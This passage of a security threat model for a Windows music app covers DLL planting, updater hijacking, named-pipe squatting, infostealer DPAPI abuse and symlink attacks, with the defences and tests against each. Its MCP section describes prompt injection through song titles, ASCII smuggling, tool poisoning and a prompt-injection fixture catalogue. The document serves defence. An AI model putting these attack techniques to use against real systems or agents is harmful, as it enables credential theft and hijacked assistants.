| Hostile link content: look-alike hosts, host in the path, user info, ports, `javascript:`/`file:`/`ms-msdt:`, UNC, traversal, percent-escapes, RTL override, duplicate parameters | Medium | `LinkRouter`: ASCII only, exact host allowlist, known routes, id checks; output is a route or an engine call, never a shell, web view or path. `ExternalUrlGuard` is not widened | `HostileLinksAreRefused`, `LinksMapToTheirTargets` |
| The protocol registered without consent, or left behind | Low | HKCU only, only when the user turns it on, deleted when turned off ("Remove" also clears another copy's registration); never HKLM/HKCR | `ShellRegistrationWritesAndRemovesHkcuKeys` (scratch key); live register/open/unregister |
| Single-instance pipe squatted, spoofed or used to impersonate | Medium | `FILE_FLAG_FIRST_PIPE_INSTANCE`, `PIPE_REJECT_REMOTE_CLIENTS`, user-only protected DACL; client `SECURITY_IDENTIFICATION`, server must be this exe in this session; receiver re-validates. Residual: a squatter can block forwarding (DoS) | `SingleInstanceForwardsToThePrimary` |
| Forwarded link lost when the client closed early (found by a 40-run stress loop) | Low | Read on `ERROR_NO_DATA`; one-byte acknowledgement | same test, stress loop clean |
| A second launch truncated the first instance's log (found in manual testing) | Low (lost evidence) | The single-instance check runs before logging starts | manual |
| Discord pipe spoofing | Low | Only title, artist, timestamps; `SECURITY_IDENTIFICATION`; other-session servers skipped; 64 KB frame cap; nothing received is acted on; off by default and needs the user's own id. Same-user spoofing accepted | `DiscordPresenceSpeaksTheIpcProtocol`, `DiscordFramesEncodeAndDecode` |
| Run-key abuse | Low | Opt-in, quoted exe path, only `--autostart` (a display hint), removed when turned off | `ShellRegistrationWritesAndRemovesHkcuKeys` |
| DLL search-order hijacking | Low | New imports are KnownDLLs (shell32, shlwapi, shcore, ole32, user32, advapi32) or API sets. `dwmapi.dll` and `dbghelp.dll` (and every other non-KnownDLL our code imports) are **fixed in part 2** (M9-08: delay-loaded from System32) | `dumpbin /dependents` + KnownDLLs check |
| Untrusted artwork reaching the shell's decoders; Windows fetching remote URLs itself | Low | Artwork from the thumbnail cache, decoded by `DecodeImage`, re-encoded as PNG; no URL is given to SMTC | `SmtcPublishesThePlayersTrack` |
| Global hotkeys taking keys from other programs | Info | All empty by default, Ctrl/Alt/Win required, media keys not offered, `RegisterHotKey` only (no keyboard hook) | `HotkeyChordsParseAndRoundTrip` |

**Residual risk:** same-user malware can still rewrite the HKCU registrations and `settings.json`, pose as Discord, or squat the single-instance pipe name before the app starts (forwarding then fails closed).

### M9 (part 2): DLL loading, crash reports, diagnostic bundle, accessibility (2026-11-26)

**Scope:** 9.8 and 9.9 plus finding M9-08. No new dependency. Findings M9-08 (now fixed) and M9-20 and up in `docs/security/findings.json`; design in ADR-0054 to ADR-0056.

**Real-world precedent researched (DLL loading):**
- DLL search-order hijacking and sideloading, MITRE [T1574.001](https://attack.mitre.org/techniques/T1574/001/): a signed app loads a planted `version.dll` (Brute Ratel C4 spoofed exactly that name); Check Point's [10 years of DLL hijacking](https://research.checkpoint.com/2024/10-years-of-dll-hijacking-and-what-we-can-do-to-prevent-10-more/) review finds most cases in an app's own folder.
- Microsoft's [triage of DLL planting](https://www.microsoft.com/en-us/msrc/blog/2018/04/triaging-a-dll-planting-vulnerability) classes the application folder as the first place searched, and [Dynamic-Link Library Security](https://learn.microsoft.com/windows/win32/dlls/dynamic-link-library-security) recommends `LoadLibraryEx` with `LOAD_LIBRARY_SEARCH_*` flags.
- Raymond Chen on [delay loads](https://devblogs.microsoft.com/oldnewthing/20101111-00/?p=12303) (the helper passes a bare name, so it falls back to the normal search) and on [`/DEPENDENTLOADFLAG`](https://devblogs.microsoft.com/oldnewthing/20250313-00/?p=110963) (it covers all import-table loads, so `0x800` alone would also refuse our own Qt DLLs; `0xA00` still searches the app folder first).
- Mozilla's updater ([loaddlls.cpp](https://sources.debian.org/src/firefox/149.0-1/toolkit/mozapps/update/updater/loaddlls.cpp)) does what we now do: System32-only search plus delay-loaded system DLLs loaded by their system path.

| Threat | Exposure | Fix / status | Test |
|---|---|---|---|
| M9-08: our own imports of non-KnownDLLs (`dbghelp`, `dwmapi`, `bcrypt`, `crypt32`, `winhttp`, `wintrust`, `userenv`, `mfplat`, `mfreadwrite`) resolved from the exe's folder first | Low | `/DELAYLOAD` for all of them (engine and ytm_ui link interfaces); the `__pfnDliNotifyHook2` hook loads each with `LOAD_LIBRARY_SEARCH_SYSTEM32` only; CrashReporter preloads dbghelp at Install. Live: stub DLLs planted next to the exe as `dbghelp`, `wintrust`, `crypt32` were ignored (System32 copies loaded) | `DelayLoadedImportsComeFromSystem32`, `LoadSystemLibraryRefusesPathsAndLoadsFromSystem32` |
| M9-20: Qt's and libcurl's own import tables name non-KnownDLLs | Low | Plugins loaded after `main()` (qwindows, qschannelbackend, native style) are covered by preloading their system imports from System32 in `HardenProcess`, so the imports bind to those. Measured: `PreferSystem32Images` set at runtime changes nothing (only at process creation), so it isn't relied on. **Residual:** load-time imports of Qt6Core/Gui/Network and libcurl (a planted `userenv.dll` stopped startup with 0xc000007b; planted `winhttp.dll` and `bcrypt.dll` were mapped). Planting needs write access to the install folder, i.e. same-user code execution. 9.10: installer-only folder, never run from Downloads, evaluate `/DEPENDENTLOADFLAG` when building Qt and curl | `PlantedCopyNextToTheExeLosesToSystem32`; live planting runs |
| M9-21: secrets in a shared diagnostic bundle (logs written before a redaction rule existed, headers in odd case or quoting, the account name, profile paths) | Medium | Second pass on the way out (`BundleRedactor`): the Logger's filter again, then credential keys in any case and quoting, auth schemes, `ya29.`/`1//` tokens, e-mails, the account's name and handle from `Engine::GetAccount()`, `%USERPROFILE%`; logs cut at a line start; settings shown as a summary with free text as `<set>`; settings.json, cookies.bin, caches and databases never included; nothing uploaded | `BundleRedactor.*` (cookie, auth, visitor/token, e-mail/account, path and hostile-input samples), `DiagnosticBundle.CollectsRedactedLogsAndCrashReports`, `DiagnosticSummaryHidesFreeTextSettings` |
| M9-22: an archive we write used for path traversal on extraction ("zip slip") or a bundle written somewhere unexpected | Low | `ZipWriter` refuses absolute, drive, backslash, `..` and duplicate names; the bundle goes only into a local folder the user picked (UNC and non-file URLs refused), written atomically | `ZipWriter.RefusesNamesThatCouldEscapeOnExtraction`, `DiagnosticBundleRefusesNonLocalFolders`, `ZipWriter.WindowsTarExtractsIt` |
| M9-23: crash artefacts holding the session (minidumps, full paths) | Medium if dumps were written | Text reports only (ADR-0054): code, meaning, frames with file names only; no stack or heap memory. abort/terminate/pure call/invalid parameter now reach the same writer. No crash trigger ships in the app | `CrashReporter.WritesAReportForEachKindOfCrash` (child process, four crash kinds), `HeaderNamesTheCodeAndPromisesNoMemory` |

**Real-world precedent researched (crash reports and bundles):** crash dumps and support bundles are a known way session tokens leak: minidumps carry whatever the stacks held (cookies, bearer tokens), and diagnostic uploads have exposed credentials when logs were attached to public tickets. Infostealers harvest session cookies precisely because they bypass the password and 2FA. Hence no dumps, a second redaction pass and nothing uploaded automatically.

### M9 (part 2): packaging and updates (2026-11-26)

**Scope:** 9.10 and 9.11: `tools/package.ps1`, the Inno Setup installer (`tools/installer/Unrecorded.iss`), the release workflow (`.github/workflows/release.yml`), the update check (`engine/*/Update`, `UpdateBridge`), version stamping, the brand assets and their generator, the startup animation, and the `ytm-desktop` to `Unrecorded` data-folder migration (`Paths`). New tool: Inno Setup 7.1.1 (gate in `docs/DEPENDENCIES.md`). Findings M9-40 to M9-49 in `docs/security/findings.json`; design in ADR-0080 to ADR-0087.

```mermaid
flowchart LR
    T["v* tag"] --> W["release.yml<br/>pinned actions, read-only"]
    W --> P["package.ps1<br/>allowlist + checks"]
    P --> A["SHA256SUMS +<br/>provenance attestation"]
    A --> D["DRAFT release<br/>(human publishes)"]
    D -.->|"user downloads in the browser"| U["installer, per user"]
    APP["app: daily check"] -->|"GET, pinned host"| GH["api.github.com"]
    GH -->|"tag only"| APP
    APP -->|"opens page"| BR["browser"]
```

**Real-world updater and installer attacks researched:**
- **Update-channel hijack with unverified payloads:** Notepad++'s WinGUp, [CVE-2025-15556](https://nvd.nist.gov/vuln/detail/CVE-2025-15556) (in CISA KEV). The hosting provider was compromised from June to December 2025 and selected users got malicious installers; fixed by verifying installer signatures (8.8.9) and then the signed XML manifest (8.9.2) ([Help Net Security](https://helpnetsecurity.com/2026/02/18/notepad-secure-update-download)). eScan antivirus fetched updates over plain HTTP for years, and attackers in the network path swapped the package to drop GuptiMiner (Avast/Gen Digital, [2024](https://gendigital.com/blog/insights/research/guptiminer-hijacking-antivirus-updates-for-distributing-backdoors-and-casual-mining)).
- **Broken signature checks:** electron-updater compared the publisher *name* to the certificate's CN instead of validating the signature ([Doyensec 2020](https://blog.doyensec.com/2020/02/24/electron-updater-update-signature-bypass.html)).
- **Signed but trojanised builds from the vendor itself:** CCleaner (2017), ASUS Live Update "ShadowHammer" (2019) and 3CX (2023). Signatures prove origin, not intent; provenance and reproducibility help, auto-install hurts.
- **Downgrade and rollback attacks** (replaying an old vulnerable release as the "latest"), the reason TUF exists.
- **Installer DLL planting:** setup programs loading DLLs from the Downloads folder ([CVE-2025-15595](https://nvd.nist.gov/vuln/detail/CVE-2025-15595), Inno Setup ≤ 6.2.1, and many NSIS-era installers), and elevated installers or updaters as privilege-escalation targets.
- **CI supply chain:** tag-moved actions (tj-actions/changed-files 2025) and over-privileged release tokens.
- **Data-folder moves:** junction or symlink planting at a path a program later renames or deletes (the classic "follow the link" file-operation bugs).

| Threat | Exposure | Fix / status | Test |
|---|---|---|---|
| A hijacked or spoofed update answer delivers code | None by design | The app never downloads or runs an update (ADR-0081). It shows a banner, and the user installs from the browser (SmartScreen, download protections) | review; `UpdateChecker.*` |
| A tampered answer steers the browser elsewhere | Low | Only `tag_name` is read; it must be `v` + strict semver from URL-safe characters; the page URL is rebuilt from it under the fixed `github.com/UnsignedCoder/unrecorded/releases/tag/` prefix, re-checked by `UpdateBridge` and by `ExternalUrlGuard`. `html_url`, asset URLs, names and notes are ignored (the fixture points them at `evil.example`) | `ParsesARealShapedReleaseAndIgnoresItsUrls`, `RefusesDraftsPrereleasesAndOddTags` |
| Redirect, plain HTTP, oversized or deep JSON | Low | Pinned URL, HttpClient refuses http, no redirects (a 3xx is an error), 256 KB cap, depth 16, no retries | `SendsOnePinnedNoRedirectRequestWithACap`, `NoUpdateWhenCurrentOrNoReleaseOrError` |
| Downgrade or "fake older latest" | Low | Offered only if strictly newer by semver precedence; drafts and pre-releases refused | `OrdersBySemverPrecedence` |
| Privacy of the check | Info | Default on, once a day; one anonymous GET (IP and version only, `Unrecorded/<v>` UA, no cookies or tokens); a toggle in Settings > About | `SendsOnePinnedNoRedirectRequestWithACap` |
| Elevated installer or updater as an escalation path | None | Per-user install (`PrivilegesRequired=lowest`), no service, no scheduled task, no elevated helper | install test |
| Installer registers more than it says, or uninstall leaves entry points | Low | Only a Start-menu shortcut. Uninstall deletes the `unrecorded://` key and the `Run` value **only when they point at this copy** (another copy keeps its own), and asks before deleting user data (default No) | install/uninstall test with planted entries |
| Shipping debug or attack-surface files | Low | `package.ps1` fails on PDBs, debug Qt DLLs, any image plugin other than `qjpeg`/`qwebp`/`qsvg`, `qmltooling`, an absolute `qt.conf` | dist check in every package run |
| Tampered Inno Setup or a tampered compiler at package time | Low | Pinned version, SHA-256 checked against GitHub's digest and the release attestation, Authenticode signer Pyrsys B.V. checked before every ISCC run (locally and in CI) | gate log |
| CI supply chain: moved action tags, token abuse | Low | Actions pinned to full SHAs (resolved through the GitHub API); `contents: read` everywhere except the final draft job (`contents: write`, `id-token`/`attestations: write`); `persist-credentials: false`; the tag must equal `project(VERSION)`; the result is a **draft** a human publishes | workflow review |
| Users can't verify an unsigned installer | Medium (until signed) | `SHA256SUMS` plus a Sigstore build-provenance attestation (`gh attestation verify`). **Open (M9-47):** obtain a code-signing certificate and add `SignTool` | — |
| Junction planted at `%APPDATA%\ytm-desktop` before the rename moves it | Low | `MigrateLegacyFolder` refuses reparse points (never followed or moved); one rename, never a copy or merge; failure keeps the old folder | `RefusesAJunctionAtTheOldName`, `NeverMergesWhenBothHoldData`, `FailedMoveKeepsEverythingInTheLegacyFolder` |
| The move breaks the encrypted session or cache key | Low | DPAPI is user-bound, not path-bound; the entropy and AAD labels keep their old text | `DpapiFilesStillOpenAfterTheMove` |
| The startup overlay blocks the UI or steals input | Low | No focus, no mouse handling; the app-wide filter only observes; a wall-clock timer ends it even when no frames render (found while measuring) | `tst_startup.qml` |
| Lookalike branding (trademark or user confusion) | Info | Original mark, no triangle or red tile; the old red play-glyph tray icon replaced | review |

**Carried over:** M9-08 (`dwmapi.dll` and `dbghelp.dll` aren't KnownDLLs). The per-user install folder is writable by the user, so it is no stronger than the user account; delay-loading those imports is being done with the crash-handling work (9.9).

**Residual risk:** until the installer is signed, a user who downloads from a look-alike site gets no SmartScreen reputation to warn them. Same-user malware can replace files in `%LOCALAPPDATA%\Programs\Unrecorded`, as it could with any per-user app.


### M13 (MCP): stats, MCP server, transport, tools, consent (2026-11-27, plan 13.10, MCP half)

**Scope:** 13.1 to 13.6 and 13.9 on `phase/13-mcp`: `engine/*/Stats`, `engine/*/Mcp`, the pipe server and `unrecorded-mcp.exe`, the consent and pairing dialogs and the AI panel. The built-in assistant (13.7) and Liner Notes UI (13.8) are reviewed on their own branch. **No new dependency:** the MCP JSON-RPC layer is our own (ADR-0012, ADR-0110); the shim reuses the already-gated header-only nlohmann/json and Win32 only (`wintrust`, `crypt32`, `advapi32`).

```mermaid
flowchart LR
    T["third-party text<br/>(titles, names, playlists)"] -->|sanitised, fields only| TOOL["tool output"]
    TOOL --> M["model (may be injected)"]
    M -->|tools/call| V{"schema + id resolve<br/>+ revision"}
    V --> G{"ConsentGate<br/>(app-computed diff,<br/>Deny default, 700 ms)"}
    G -->|allowed| Q["queue write<br/>+ undo snapshot"]
    G -->|denied / timeout| X["nothing changes"]
    S["squatter / wrong signer"] -.->|refused before a byte| SHIM["unrecorded-mcp.exe"]
```

**Real-world precedent researched (2026-11-27):**
- **Tool poisoning and rug pulls:** hidden instructions in tool metadata, or descriptions that change after approval ([Invariant Labs](https://invariantlabs.ai/blog/mcp-security-notification), [CSA whitepaper](https://labs.cloudsecurityalliance.org/research-rb/csa-whitepaper-mcp-security-tool-poisoning-20260506-csa-styl/), [Elastic](https://www.elastic.co/security-labs/threat-command/mcp-tools-attack-defense-recommendations)); CyberArk's "full-schema poisoning" extends it to parameter names and types.
- **Prompt injection through tool output / toxic agent flows:** the GitHub MCP exploit, where a public issue steered an agent into leaking private repositories ([Invariant Labs](https://invariantlabs.ai/blog/mcp-github-vulnerability), [Simon Willison's "lethal trifecta"](https://simonwillison.net/2025/May/26/github-mcp-exploited)).
- **Local MCP servers reachable from the browser:** CVE-2025-49596 (MCP Inspector RCE through DNS rebinding of a localhost proxy, CVSS 9.4; [Oligo](https://www.oligo.security/blog/critical-rce-vulnerability-in-anthropic-mcp-inspector-cve-2025-49596), [Tenable](https://www.tenable.com/blog/how-tenable-research-discovered-a-critical-remote-code-execution-vulnerability-on-anthropic)); CVE-2025-6514 (mcp-remote command injection from a hostile server during the handshake); CVE-2025-58444 (Inspector XSS).
- **Named-pipe squatting and confused deputies:** PsExec's `PSEXESVC` pipe could be pre-created by a low-privilege process because the server didn't insist on being first ([Tenable](https://medium.com/tenable-techblog/psexec-local-privilege-escalation-2e8069adc9c8)); rogue pipe servers impersonating their clients ([Elastic rule](https://www.elastic.co/guide/en/security/master/privilege-escalation-via-rogue-named-pipe-impersonation.html), MITRE T1134).
- **Confused deputy through consent UIs:** a model asking the user to approve something described in its own words (the reason we never show AI text in the dialog), and consent fatigue from repeated prompts.

| # | Finding | Exposure | Fix / status | Test |
|---|---|---|---|---|
| M13-01 | Third-party strings (titles, artists, playlist names) carrying instructions, bidi overrides, zero-width or tag characters ("ASCII smuggling"), escape codes, 10k-character payloads, fake JSON-RPC or fake tool calls | High (we can't stop an external model from being injected) | Strings appear only as **values of structured fields**, through `Mcp::SanitizeText` (controls, bidi, zero-width, tags, private use, noncharacters removed; whitespace collapsed; 200/120 code points); tool descriptions say values are untrusted; app-written error texts never embed them; the consent dialog shows canonical metadata and an app-written summary only | `MusicTools.PromptInjectionCatalogueComesOutAsSanitisedData` with `tests/fixtures/synthetic/mcp/injection_catalogue.json`, `OutputSanitizer.*` |
| M13-02 | Tool poisoning / rug pull from *our* side: descriptions or schemas changing after a client approved them | Low | Tool definitions are compiled into the app, sorted, and `listChanged: false` is declared; nothing third-party ever reaches a description, name or schema. A golden transcript fails if the published contract changes | `McpCore.GoldenTranscript`, `MusicTools.PublishesTheMvpSetAndNoAccountWrites` |
| M13-03 | The plan's "Everyone denied" DACL, taken literally, would deny the owner too (Everyone includes them) | Medium (the pipe would be unusable, or someone "fixes" it with an allow-Everyone) | Protected DACL with one allow for the user's SID, explicit denies for Network and Anonymous, **no Everyone ACE** (implicit deny), Medium no-write-up label so Low-IL sandboxes can't connect | `McpPipe.SecurityDescriptorIsOwnerOnlyWithNoEveryoneAce` |
| M13-04 | Pipe squatting: another process creates `unrecorded-mcp-<SID>-<session>` first and harvests credentials or feeds the shim a fake MCP server | High if unhandled | Server: `FILE_FLAG_FIRST_PIPE_INSTANCE`, failure is a security alert with no fallback name, and the next instance is created before one is handed over so the name is never free. Shim: checks the server PID's image (`Unrecorded.exe` in its own folder), session, user and Authenticode signer **before sending a byte** | `McpPipe.SquattedNameIsASecurityEventWithNoFallback`, `McpShim.RefusesASquatterServingThePipe` |
| M13-05 | Wrong or missing signer on the server | High in release | Shim requires the server's signer thumbprint to equal its own. Dev builds accept exactly "both unsigned" behind `YTM_MCP_ALLOW_UNSIGNED_DEV`, which configure refuses with `YTM_RELEASE_BUILD` and the source `#error`s on; a signed shim never accepts an unsigned or differently signed server | `McpShim.SignerRuleNeverAcceptsAWrongOrMissingSigner`, `McpShim.VerifySignerTellsSignedFromUnsigned` |
| M13-06 | Remote clients, other users, other sessions, or any program other than our shim on the pipe | Medium | `PIPE_REJECT_REMOTE_CLIENTS` plus `GetNamedPipeClientComputerName` must fail; client session and token user must match; image must be the shipped shim; the shim connects with `SECURITY_IDENTIFICATION` so the server can't impersonate it | `McpPipe.RemotePathClientsAreRejected`, `McpService.ClientsThatAreNotTheShippedShimAreRefused` |
| M13-07 | Self-reported identity (`clientInfo.name` "Claude", or a name with instructions) shown in consent | Medium (confused deputy) | Identity = the shim's verified parent process (toolhelp parent, PID reuse checked by creation time, same user and session) with its Authenticode signer; `clientInfo.name` is sanitised and shown only as "calls itself …" in the client list | `McpCore.GoldenTranscript` (sanitised hint), `McpShim.EndToEnd…` (display name is the verified parent), `ytm_ai_tests` |
| M13-08 | A stolen pairing credential reused by another program | Medium | Only the SHA-256 is stored, bound to the verified image and signer thumbprint; a credential from a different image is refused and raises an alert; a changed thumbprint re-pairs. A signed client moving to a new versioned folder (same signer, same file name) keeps its pairing. **Residual:** same-user malware can read the DPAPI blob *and* run the paired program (ADR-0013's honest limit) | `McpService.PairingBindsTheCredentialToTheVerifiedProgram` |
| M13-09 | AI searches land in the user's YouTube Music search history (data the user didn't type) | Low | Not fixed: no InnerTube flag for history-free search is known. Mitigated: every query is shown in the activity panel, 3 per turn and 6 per minute per client, plain text ≤ 100 characters. Follow-up: recon whether the WEB_REMIX search can be sent without a history write | `MusicTools.SearchCapsAndQueryChecksHold` |
| M13-10 | A looping or injected model bursting InnerTube on the user's account | Medium (account safety) | One shared AI bucket (burst 4, 12 a minute) in front of the account RateLimiter that **fails instead of waiting**; per-connection request limit (burst 30, 2/s) and 4 calls in flight | `MusicTools.AiBucketLimitsInnerTubeTraffic`, `McpCore.RateAndConcurrencyLimitsPerConnection` |
| M13-11 | Consent fatigue / prompt spam, and approving by reflex | Medium | Deny focused and on Enter/Esc; Allow disabled for 700 ms (UI) and refused inside the lock by the engine; one pending prompt per client; 3 denials or timeouts in 5 minutes suspend the client; grants only for `queue_add` (30 songs / 15 min) and `playback_control`, never for `queue_replace` or anything that empties the queue, never while hosting a Jam; Jam guests are refused | `ConsentGate.*`, `MusicTools.GrantBudgetHoldsAcrossCalls`, `ytm_ai_tests` |
| M13-12 | A stale AI view clobbering the user's queue edits, or an irreversible write | Medium | `expected_revision` checked before prompting and again atomically inside `QueueModel` after consent; one-step undo (adds remove exactly their items; a replace restores only if nothing changed since) | `MusicTools.WritesAlwaysPassTheGateAndAreRevisionChecked`, `…ReplaceIsNeverGrantedAndUndoRestoresTheSnapshot`, `QueueModel.AiWritesAreAtomic…` |
| M13-13 | Exfiltration channels (public playlists, likes) and account writes | High if present | Not in the MVP (B2): no tool writes to the account; a test fails if a playlist or like tool appears | `MusicTools.PublishesTheMvpSetAndNoAccountWrites` |
| M13-14 | Incognito or paused-recording plays leaking through stats or tools | High (privacy) | They are never written (HistoryRecorder); StatsService reads only `listening.db` via its own read-only, `query_only`, defensive connection | `StatsService.IncognitoPlaysNeverReachStats`, `MusicTools.ExcludeKnownFiltersOnOurSideAndIncognitoNeverLeaks` |
| M13-15 | Hostile JSON-RPC framing: deep nesting, huge lines, batches, wrong types, duplicate ids, requests before `initialize`, sampling/roots/elicitation requests | Medium | `ParseJson` 1 MB / depth 64, transport line cap closes the connection, batches −32600, type mismatches −32602 (nlohmann exceptions caught locally), duplicate ids refused, −32001 before initialize, sampling/elicitation/roots/`server/discover` −32601; we never send requests | `McpCore.FuzzFramingNeverCrashesAndAlwaysAnswersWellFormed` (20,000 mutated messages), `McpCore.OversizeAndDeepMessagesAreRejected`, `McpPipe.LinesAreFramedAndOversizeLinesDisconnect` |
| M13-16 | DNS rebinding / browser CSRF against a localhost listener (CVE-2025-49596 class) | n/a | No TCP or HTTP listener exists (ADR-0013); a web page can't open a named pipe | design |
| M13-17 | DLL planting and loader abuse in the shim (it runs from wherever the client starts it) | Medium | Static CRT; imports only kernel32/advapi32 (KnownDLLs), wintrust/crypt32 delay-loaded after `SetDefaultDllDirectories(SYSTEM32)`; `/DEPENDENTLOADFLAG:0x800`; mitigations: Microsoft-signed DLLs only, no remote or low-label images, no dynamic code, extension points off, strict handles; CFG and CET | `dumpbin /dependents` (kernel32, advapi32; delay: wintrust, crypt32) recorded at build |
| M13-18 | The shim's credential write following a planted link (ADR-0141 class) | Low | Refuses a linked folder, unlinks whatever holds the temp name, creates it fresh, renames by handle | review |
| M13-19 | Logs or the activity panel carrying history or arguments | Low | Logs carry method and tool names only (method names sanitised); the panel shows app-written summaries plus the search query (on purpose, B2/M12) | review |
| M13-20 | `ai_actions` audit table (90-day retention) not persisted | Info | The activity log is in memory for the session (ADR-0113) so this branch doesn't change `listening.db`'s schema while 5.9.6 did; persisting it, with deletion on "delete history", is a follow-up | — |
| M13-21 | Tray notification approving a request | n/a | The notice carries no action; clicking the tray icon only brings the window up, where the dialog waits with Deny focused | review |

**End to end (2026-11-27):** the real Claude Code CLI (2.1.317), with a throwaway `--strict-mcp-config` file (the user's Claude settings untouched), connected through `unrecorded-mcp.exe` to a debug `Unrecorded.exe` on a temporary profile. Pairing showed "claude.exe (Anthropic, PBC)" (signature verified), a second run reused the DPAPI credential without a prompt, and `get_queue` → `search_catalog` → `queue_add` (approved in the consent dialog) → `get_queue` went from revision 0 to 1. The dialogs were answered through UI Automation (accessible names) because the display may be asleep.

**Residual risk:** an external model can still be injected and can still pass what it read to its other tools (B2: disclosed in Settings > AI); same-user malware can impersonate a paired client; AI searches may enter the account's search history (M13-09).
### Open findings pass (2026-11-27)

**Scope:** every finding in `docs/security/findings.json` that was not yet `fixed` or `mitigated`: M0-09, M0-10, M6-23, M6-24, M9-06 and M9-47. Branch `security/open-findings`. The design is in ADR-0140 to ADR-0144. No new third-party dependency: everything uses Windows APIs (CNG/NCrypt, WinTrust) or our own code, and `signtool.exe` comes from the Windows SDK that is already on the build machine.

```mermaid
flowchart LR
    subgraph Disk["Secrets and files at rest"]
        C["cookies.bin / cache key"] -->|"M0-09"| TPM["DPAPI + TPM-wrapped key"]
        F["every rename / replace"] -->|"M0-10"| SF["SafeFs: no-follow,<br/>verified handles"]
    end
    subgraph Net["Bytes from the network"]
        MP4["googlevideo MP4"] -->|"M6-23"| GATE["Mp4ValidatingSource"] --> MF["Media Foundation<br/>(in-box only)"]
        UPD["update check"] -->|"M6-24"| NOTIFY["notify only"]
    end
    subgraph Local["Local peers and releases"]
        PIPE["discord-ipc-N"] -->|"M9-06"| SIG["server signed by Discord Inc.?"]
        REL["installer"] -->|"M9-47"| SIGN["SignTool pipeline<br/>(certificate pending)"]
    end
```

**M0-09: infostealers abusing DPAPI as the user. Accepted, scope reduced (ADR-0140).**

*How attackers do it:*
- Infostealers call `CryptUnprotectData` inside the user's session. Or they copy the blob together with the user's DPAPI master-key files and decrypt offline, using the password, a cracked master-key hash (hashcat 15300) or the domain backup key. Tools: [SharpDPAPI](https://github.com/GhostPack/SharpDPAPI), Mimikatz `dpapi::`; see [SpecterOps](https://specterops.io/blog/2018/08/22/operational-guidance-for-offensive-user-dpapi-abuse/).
- Chrome's elevated App-Bound Encryption (July 2024) was bypassed within weeks by Lumma, Meduza, Whitesnake, StealC and Glove Stealer, through `IElevator` COM abuse, remote debugging and ChromeKatz memory reads ([Elastic](https://www.elastic.co/security-labs/katz-and-mouse-game), [SecurityWeek](https://www.securityweek.com/glove-stealer-malware-bypasses-chromes-app-bound-encryption/), [Kaspersky on VoidStealer](https://www.kaspersky.com/blog/chrome-application-bound-encryption-bypass-voidstealer/55735/)).
- Signal Desktop moved its plaintext key to Electron `safeStorage` (DPAPI) in 2024 ([BleepingComputer](https://www.bleepingcomputer.com/news/security/signal-downplays-encryption-key-flaw-fixes-it-after-x-drama/), [PR 6849](https://www.github.com/signalapp/Signal-Desktop/pull/6849)). That is where we already were, and [Electron says](https://electronjs.org/docs/latest/api/safe-storage) it doesn't stop same-user apps.
- Google's answer for Chrome is TPM-bound keys ([DBSC on Windows](https://developer.chrome.com/blog/dbsc-windows-announcement)). It notes that software alone can't prevent exfiltration; the goal is to make what is stolen worthless.

*Options weighed:*

| Option | Why not |
|---|---|
| An elevated broker (ABE-style) | Needs an admin-installed service, and is still bypassed |
| Windows Hello / `KeyCredentialManager` | Needs a user gesture per use; unattended playback can't give one |
| DPAPI-NG `LOCAL=user` | Same binding as DPAPI |
| Per-process binding | No Windows API offers it for unpackaged apps |

**Chosen:** a user-scoped, non-exportable RSA key in the Microsoft Platform Crypto Provider (the TPM) wraps a per-blob AES-GCM key, on top of the unchanged DPAPI layer.

| Threat | Before | After | Test |
|---|---|---|---|
| Stolen `cookies.bin` or cache key plus the DPAPI master keys or password, decrypted on another machine | decrypts | **blocked**: the wrap key never leaves this TPM | `ABlobIsUselessOnceTheTpmKeyIsGone` |
| Bulk offline harvesting | cheap | each decryption is a live TPM operation (about 90 ms) on the victim's PC | timing in `docs/PERFORMANCE.md` |
| Tampered envelope (header, wrapped key, nonce, ciphertext, truncation) or hostile key name | n/a | refused: the GCM AAD covers the header, and key names are a closed charset | `TpmWrappedRoundTripAndTamperDetection`, `HostileHeadersAreRejectedWithoutTouchingTheTpm` |
| Existing users | n/a | DPAPI-only blobs are migrated in place, atomically, keeping the same cache key bytes | `CredentialStoreMigratesALegacyBlob`, `CacheKeyMigrationKeepsCachedAudioReadable`; also run live with `ytm-cli login-import` in a temp home (`cookies.bin` written as `UNRT`) |
| No TPM, or a VM without one | n/a | DPAPI-only, as before | `CredentialStoreWithoutTpmStillWorks`, `DpapiOnlyRoundTripKeepsTheLegacyFormat` |
| Transient TPM failure | n/a | `DeviceError`: nothing is discarded, and the cache is off for that run | review |
| Tests touching the real key | n/a | under `YTM_DESKTOP_HOME` the key name gets a home hash; TPM tests use per-process names and delete them | `DefaultKeyNameIsolatesOverrideHomes` |

**Still not stopped:** code running as the user on this PC can ask the TPM exactly as we do, or read the cookies from our memory. The status stays **accepted**: this is a mitigation, not a fix. Side effects: if the TPM is cleared, the motherboard is replaced or the profile roams to another PC, the user must sign in again and the audio cache starts empty.

**M0-10: symlink/junction attacks on renames. Fixed (ADR-0141).**

*How attackers do it:*
- James Forshaw's [symbolic-link testing tools](https://projectzero.google/2018/04/windows-exploitation-tricks-exploiting.html) combine junctions with `\RPC Control` object-manager links to give a standard user symlink behaviour. This turned a privileged "controlled move/rename = arbitrary file write" into SYSTEM in many products:
  - Mozilla's maintenance service ([bug 1481907](https://bugzilla.mozilla.org/show_bug.cgi?id=1481907));
  - CVE-2015-2370 ([NetSPI](https://www.netspi.com/blog/technical/exploiting-ms15-076-cve-2015-2370));
  - ESET CVE-2024-0353 ([ZDI](https://www.zerodayinitiative.com/blog/2024/7/29/breaking-barriers-and-assumptions-techniques-for-privilege-escalation-on-windows-part-1));
  - [CVE-2023-37250](https://atos.net/en/lp/cybershield/roaming-and-racing-to-get-system-cve-2023-37250);
  - see also [TROOPERS19, "Abusing privileged file operations"](https://troopers.de/downloads/troopers19/TROOPERS19_AD_Abusing_privileged_file_operations.pdf) and [CyberArk, "Follow the Link"](https://www.cyberark.com/resources/all-blog-posts/follow-the-link-exploiting-symbolic-links-with-ease).
- Hard links on a fixed `.tmp` name, and `ofstream(trunc)`, are the same class.

*Audit:* every rename, replace and fresh-file write was reviewed.

| Path | Was | Now |
|---|---|---|
| `AtomicFileWriter`: audio cache store, the downloader (via `EncryptedFile`), inventory, cache key, queue, lyrics, thumbnails, update state, diagnostic bundle | `CreateFileW(CREATE_ALWAYS)` on `.tmp`, which follows links and truncates hard links; `MoveFileExW` by name | `SafeFs::CreateNewFile`: unlink, then `CREATE_NEW` with `FILE_FLAG_OPEN_REPARSE_POINT`, checked with `GetFinalPathNameByHandleW`. The rename goes **through the exclusive handle** while the destination folder is pinned, with a flush before and after |
| Settings save and quarantine | `ofstream` + `filesystem::rename` | `WriteFileAtomic`, `SafeFs::Rename` |
